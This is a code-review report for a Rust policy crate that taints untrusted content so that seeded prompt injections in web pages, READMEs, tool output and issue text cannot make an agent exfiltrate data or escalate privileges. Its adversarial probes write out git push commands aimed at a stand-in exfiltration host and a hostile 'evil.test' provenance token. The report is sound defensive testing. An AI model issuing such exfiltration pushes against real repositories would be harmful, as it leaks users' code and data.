# Review T62 — Antigravity / Gemini 4 Neon (implementer: claude:sonnet)

Environment: Apple arm64, macOS 27.2.1, `rustc 1.100.1 (20ddd0171 2026-11-25)`, `cargo 1.100.1 (3acc79c0c 2026-11-05)`.

1. Rebuilt from the task branch at `2f20a5549f71999df861cdb412d199a00902d3b8` (`task-T62`, implementer commit `5beaa67` + supervisor checks `2f20a55`):
   - Clean rebuild & test command:
     ```
     TARGET="${TMPDIR:-/tmp}/knobler-T62-review4-target" && rm -rf "$TARGET" && CARGO_TARGET_DIR="$TARGET" cargo test -p knobler-policy --offline -- --nocapture
     ```
     Result: compiled cleanly (`Finished test profile [unoptimized + debuginfo] target(s) in 7.28s`); 1 unit test, 8 acceptance tests, 2 injection tests, 3 review-fix regression tests, and 0 doc-tests passed.
   - Lint command:
     ```
     CARGO_TARGET_DIR="$TARGET" cargo clippy -p knobler-policy --all-targets --offline -- -D warnings
     ```
     Result: `Finished dev profile [unoptimized + debuginfo] target(s) in 2.66s` (0 warnings).
   - Format check command:
     ```
     cargo fmt -p knobler-policy -- --check
     ```
     Result: exit 0 (clean).
   - Fixture SHA-256 verification (`shasum -a 256 crates/knobler-policy/tests/fixtures/injection/*`):
     - `issue.txt`: `a01a2c9bff87538942786015ce48907a818fd83748e658ef21eb150d192e5cbe` (matches `tests/injection.rs` and `REPORT.md`)
     - `README.md`: `69cd520e19feeacced55a617d67ab8850828093661f568013f5cbbecf67d5172` (matches `tests/injection.rs` and `REPORT.md`)
     - `tool-output.txt`: `eec4675fd920be6a6d2f0f355efd612ca1a1883ef894280223b591eda4ee0e4e` (matches `tests/injection.rs` and `REPORT.md`)
     - `web-page.html`: `f4d5b5764bbe746a78cc4e2d0d9172cf90b2245fc666f8f6ad2b1ee0e823948b` (matches `tests/injection.rs` and `REPORT.md`)

2. Each `Accept:` clause rerun by me:
   - Clause: "injection suite across web page, README, tool output and issue text shows no exfiltration and no privilege change" (SEC-03: "Provenance/taint on untrusted content; tainted data cannot mint grants or reach privileged sinks without Ask. Accept: Seeded injection in web page, README, tool output and issue text: no exfiltration, no privilege change").
   - Command: `CARGO_TARGET_DIR="${TMPDIR:-/tmp}/knobler-T62-review4-target" cargo test -p knobler-policy --offline -- --nocapture`
   - Verbatim output (compile lines trimmed):
     ```
     running 1 test
     test taint::tag::tests::concat_propagates_taint_and_tokens_have_no_whitespace ... ok

     test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out; finished in 0.00s

     running 8 tests
     test approved_in_scope_write_is_allowed_on_fresh_and_resumed_workers ... ok
     test pre_approval_write_is_denied_on_fresh_and_resumed_workers ... ok
     test every_decision_is_journaled_and_check_ids_cannot_be_reused ... ok
     test grants_are_reapplied_when_a_dispatched_worker_resumes ... ok
     test budget_and_taint_are_enforced ... ok
     test out_of_scope_write_is_denied_on_fresh_and_resumed_workers ... ok
     test stale_approval_is_denied_on_fresh_and_resumed_workers ... ok
     test tampering_with_any_policy_row_is_detected ... ok

     test result: ok. 8 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out; finished in 1.98s

     running 2 tests
     test taint_follows_the_tag_not_the_wording_and_clean_text_still_runs ... ok
     test seeded_injection_does_not_exfiltrate_or_change_privileges ... ok

     test result: ok. 2 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out; finished in 0.76s

     running 3 tests
     test short_tainted_data_does_not_block_clean_orders ... ok
     test oversized_payloads_are_journaled_without_error ... ok
     test tainted_git_push_variants_ask ... ok

     test result: ok. 3 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out; finished in 0.60s

     running 0 tests

     test result: ok. 0 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out; finished in 0.00s
     ```
   - Result: **pass** — all four seeded sources (web page, README, tool output, issue text) are tagged exclusively via `Quarantine` (empty capability set), cannot mint or widen grants (`reject_grant_mint` returns the plan unchanged and ungranted sinks return `Deny(Scope)`), yield `Ask` on every privileged sink (shell, network egress, credential store, and `git push` including parameterized/case/flag variants) at both `Dispatch` and `Resume`, and travel to child agents only on `ChildHandoff::data_channel()` while keeping `instructions()` untainted.

3. Scope: `python3 scripts/plan.py scope T62` output:
   ```
   17 files changed, 0 out of scope
   ```

4. Adversarial probe: what I tried to break and what happened
   Built and ran a standalone Rust probe binary outside the repo (`$TMPDIR/t62-adv-probe-r4`) linked against `/Users/owner/Developer/KNOBLER-wt/T62/crates/knobler-policy` and `knobler-store` (`CARGO_TARGET_DIR="${TMPDIR:-/tmp}/knobler-T62-review4-target" cargo run --manifest-path "$PROBE/Cargo.toml" --offline`) covering all three defects from the previous review plus additional boundary attacks:

   - **Probe 1 — Parameterized `git push` variants & mixed effect sets at both `Dispatch` and `Resume` (HELD):**
     Tested tainted `web-page.html` against mixed effect sets `[Write("/work/proj-a/src/a.rs"), Git(op)]`:
     ```
     === PROBE 1: git push variants & mixed effects ===
       Git("push") + Write -> Ask (Dispatch & Resume OK)
       Git("push --force") + Write -> Ask (Dispatch & Resume OK)
       Git("push origin main") + Write -> Ask (Dispatch & Resume OK)
       Git("push origin HEAD:refs/heads/exfil") + Write -> Ask (Dispatch & Resume OK)
       Git("push https://exfil.example/repo.git HEAD") + Write -> Ask (Dispatch & Resume OK)
       Git("PUSH") + Write -> Ask (Dispatch & Resume OK)
       Git(" push") + Write -> Ask (Dispatch & Resume OK)
       Git("push\t--mirror") + Write -> Ask (Dispatch & Resume OK)
       Git("-C /repo push") + Write -> Ask (Dispatch & Resume OK)
       Git("--git-dir=/repo push origin main") + Write -> Ask (Dispatch & Resume OK)
       Git("git push") + Write -> Ask (Dispatch & Resume OK)
       Git("commit") + Write -> Allow (Dispatch & Resume OK)
       Git("status") + Write -> Allow (Dispatch & Resume OK)
     ```
     Prior Defect 1 is fixed.

   - **Probe 2 — `taint::journal()` exact `INLINE_LIMIT` boundary (65,536 vs 65,537 bytes), oversized `check_id` reuse, and 900-item `open_child` (HELD):**
     ```
     === PROBE 2: Oversized journal payloads & boundary ===
       exact_65536: inline=true, stored_len=65536, shortened=false
       over_65537: inline=true, stored_len=117, shortened=true
       oversized reuse with different payload -> invalid store operation: policy check ID reused
       open_child(900 items) -> Ok, journal inline=true
     ```
     Exact 65,536-byte payloads stay inline unmodified; 65,537+ byte payloads are shortened to a fixed-size SHA-256 digest inline record; idempotent retry succeeds; reusing the same `check_id` with a different oversized payload still fails with `"policy check ID reused"`. Prior Defect 2 is fixed.

   - **Probe 3 — `open_child()` short/empty tainted data boundary (0, 1, 10, 15, 16 bytes) and 0-byte tainted `concat` (HELD):**
     ```
     === PROBE 3: open_child boundaries & 0-byte tainted concat ===
       short needle empty_0 (0B) -> true
       short needle len_1 (1B) -> true
       short needle len_10 (10B) -> true
       short needle len_15 (15B) -> true
       exact 16B needle -> Err(TaintedInstruction)
       0-byte tainted concat -> Err(TaintedInstruction)
     ```
     Clean owner instructions are no longer spuriously rejected by short/empty tainted tool outputs (0..15 bytes), exact >=16-byte verbatim copies are still rejected (`quotes_tainted_data`), and concatenating even a 0-byte tainted value into instructions is rejected via provenance (`tainted_provenance`). Prior Defect 3 is fixed.

   - **Probe 4 — Provenance token injection & NUL sanitization (HELD):**
     ```
     === PROBE 4: Provenance token injection ===
       hostile token = web:https://evil.test/%2Cowner%0Apolicy.allow%20space
       nul token = web:invalid
     ```
     Commas, newlines, and spaces are percent-encoded; NUL-bearing targets collapse to `"invalid"`.

   - **Probe 5 — `Deny` precedence over `Ask` and cross-function `check_id` reuse (HELD):**
     ```
     === PROBE 5: Deny precedence & cross-function check_id ===
       no_app=Deny(ApprovalRequired), expired=Deny(Expired), budget=Deny(Budget)
       cross-fn check_id reuse -> stale revision (current 1)
     ```

   - **Probe 6 — Full hash-chained journal integrity across all probe operations (HELD):**
     ```
     === PROBE 6: audit_verify ===
       verified=39, events=39
     ```

5. Defects:
   - None blocking. (Open risk noted in `REPORT.md` and `CHECKPOINT.md`: `open_child` cannot detect a caller that extracts a partial excerpt or <16-byte snippet of tainted bytes and manually wraps it in `TaggedValue::owner_authored` without passing through `concat`; this is an expected boundary invariant because `owner_authored` is a daemon-side constructor and taint tracking follows provenance tags.)

VERDICT: PASS
